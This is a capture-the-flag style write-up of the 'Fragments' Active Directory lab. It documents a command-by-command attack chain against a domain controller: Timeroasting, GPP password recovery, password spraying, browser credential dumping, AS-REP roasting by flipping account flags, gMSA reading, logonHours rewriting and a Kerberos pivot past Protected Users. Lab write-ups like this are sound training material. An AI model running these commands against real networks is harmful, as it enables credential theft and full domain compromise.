---
title: "Fragments"
description: "NFS recon → Timeroasting → GPP password → UAC-attribute abuse (AS-REP) → gMSA read → logonHours rewrite → Protected Users bypass with Shadow Creds."
date: 2026-11-25
platform: "Windows"
category_label: "Active Directory"
difficulty: "Insane"
lab: "HackSmarter"
tags: [active-directory, timeroasting, gpp, as-rep-roasting, gmsa, bloodyad, protected-users, shadow-credentials]
---

## Setup

A single in-scope host — the Domain Controller — reached over VPN with no credentials. Objective: initial access, then lateral movement and privesc to full domain compromise.

![Fragments lab objective]({{ '/assets/img/fragments/01-setup.png' | relative_url }})
*One host in scope (`DC01`, 10.0.27.48); get in, then work up to the whole domain.*

## Enumeration

Full Nmap against `DC01.fragments.local` (10.0.27.48) — alongside the usual DC ports, **NFS** (111/2049) was exposed.

```bash
showmount -e 10.0.27.48
```

An `/incidents` export was mountable:

```bash
mkdir /tmp/mnt
sudo mount -t nfs 10.0.27.48:/incidents /tmp/mnt
```

> Note: a timeout on mount cleared after resetting the machine.

It held two **incident-response logs**:

<details markdown="1">
<summary>IR log clues</summary>

- `IR_20260122_ACC.log` — a user account attribute was accidentally modified, breaking the account; hints at a misconfiguration such as a missing pre-auth requirement or a plaintext password in a description field.
- `IR_20260202_FRG0310.log` — a Defender detection on workstation `FRG0310` (a computer account): unusual PowerShell execution and credential-caching anomalies, plus repeated failed auth from a user session.
</details>

SMB allowed null login (guest disabled), but null couldn't enumerate shares. The logs also revealed a machine account `FRG0310$`. A UDP scan showed `123/UDP` open → **Timeroasting**.

<div class="callout" markdown="1">

**Timeroasting** abuses Microsoft's authenticated NTP extension (MS-SNTP): an unauthenticated attacker can obtain a crackable hash derived from a **computer account** password and crack it offline.

</div>

```bash
nxc smb 10.0.27.48 -u '' -p '' -M timeroast
hashcat -a 0 -m 31300 timeroasting-frag.txt rockyou.txt --username
```

The cracked password worked for `FRG0310$`.

## Access as `c.white`

With the machine account, `gpp_password` finally hit — a `Groups.xml` in SYSVOL held a decryptable password:

```bash
nxc smb 10.0.27.48 -u 'FRG0310$' -p '[redacted]' -M gpp_password
nxc smb 10.0.27.48 -u 'FRG0310$' -p '[redacted]' --users
nxc smb 10.0.27.48 -u users.txt -p '[redacted]' --smb-timeout 30
```

The password sprayed to `c.white`, who's in the `REMOTEMGMT` group → Evil-WinRM and `user.txt`:

```bash
evil-winrm -i 10.0.27.48 -u c.white -p '[redacted]'
```

![tree showing c.white's user.txt]({{ '/assets/img/fragments/03-user-tree.png' | relative_url }})
*Evil-WinRM as `c.white` — `user.txt` on the Desktop.*

## Harvesting browser creds → `j.woods` / `d.goggins`

`c.white`'s profile had an **Opera GX** directory. Dumped saved data with `hack-browser-data`:

```bash
.\hack-browser-data.exe dump -b 'opera-gx' -p 'C:\Users\c.white\appdata\roaming\Opera GX Stable' -d C:\Users\c.white\Desktop\output
```

`bookmark.json` held Base64 that decoded to an internal "password vault" JSON with two users — `j.woods` and `d.goggins` (passwords redacted). `d.goggins` auth failed with `STATUS_INVALID_LOGON_HOURS` (account time-restricted); `j.woods` worked but had no obvious BloodHound path.

## UAC attribute abuse → AS-REP roast Olivia

`bloodyAD` showed `j.woods` has `userAccountControl: WRITE` over `o.rodrigo`:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' get writable --detail
```

Tying this back to the IR log ("messed up one of the account attributes"), add `DONT_REQ_PREAUTH` to make Olivia AS-REP-roastable:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' add uac o.rodrigo -f DONT_REQ_PREAUTH
impacket-GetNPUsers fragments.local/o.rodrigo -dc-ip 10.0.27.48 -no-pass
```

That errored with `KDC_ERR_CLIENT_REVOKED` — the account was also disabled. Clear `ACCOUNTDISABLE`, re-roast, crack with John:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' remove uac o.rodrigo -f ACCOUNTDISABLE
```

## gMSA → logonHours rewrite → `d.goggins`

Olivia has `ReadGMSAPassword` over `PROD$`:

```bash
nxc ldap dc01.fragments.local -u o.rodrigo -p '[redacted]' --gmsa
```

![BloodHound: o.rodrigo ReadGMSAPassword over PROD$]({{ '/assets/img/fragments/02-bloodhound-gmsa.png' | relative_url }})
*`o.rodrigo` → `MANAGEMENT` → `ReadGMSAPassword` over the `PROD$` gMSA.*

`PROD$`'s writable ACLs (via `bloodyAD ... get writable --detail`) included `logonHours: WRITE` on `d.goggins`. Set all 21 bytes to `0xFF` to remove the time restriction that blocked login earlier:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'PROD$' -p '[redacted]' \
  set object 'd.goggins' logonHours -v '////////////////////////////' --b64
```

`d.goggins` now authenticates, and has outbound control over `ADMINACCS`:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'd.goggins' -p '[redacted]' add groupMember 'ADMINACCS' 'd.goggins'
```

`ADMINACCS` has `GenericAll` over `shareadmin`, so `ForceChangePassword` it. `shareadmin` has ~50 outbound object controls — most interesting is `IIS_IUSRS` (holds `SeImpersonatePrivilege` by default).

## Protected Users bypass (Shadow Credentials)

Adding `c.white` to `IIS_IUSRS` failed via both `bloodyAD` and `net rpc` — `shareadmin` is in **Protected Users**, which blocks NTLM/CredSSP. Get a Kerberos TGT and act with `-k`:

```bash
impacket-getTGT 'fragments.local/sharedadmin:[redacted]'
export KRB5CCNAME=sharedadmin.ccache
bloodyAD --host dc01.fragments.local -d fragments.local -k add groupMember 'IIS_IUSRS' 'c.white'
```

`c.white` now holds `SeImpersonatePrivilege`. The planned potato step (`SigmaPotato.exe`) was caught by Defender.

> **Status: in progress.** This box isn't finished — the final `SeImpersonate` → SYSTEM step needs an AV-evasion pass. I'll update the writeup once it's rooted.

## Takeaways

- Exposed NFS exports are an easy unauthenticated recon win, and IR-log "clues" in labs usually map to a real misconfig.
- `bloodyAD`'s `get writable --detail` surfaces granular, attribute-level ACLs (`userAccountControl`, `logonHours`) that BloodHound's pre-defined edges miss.
- Protected Users blocks NTLM — pivot to Kerberos (`-k`) rather than fighting it.
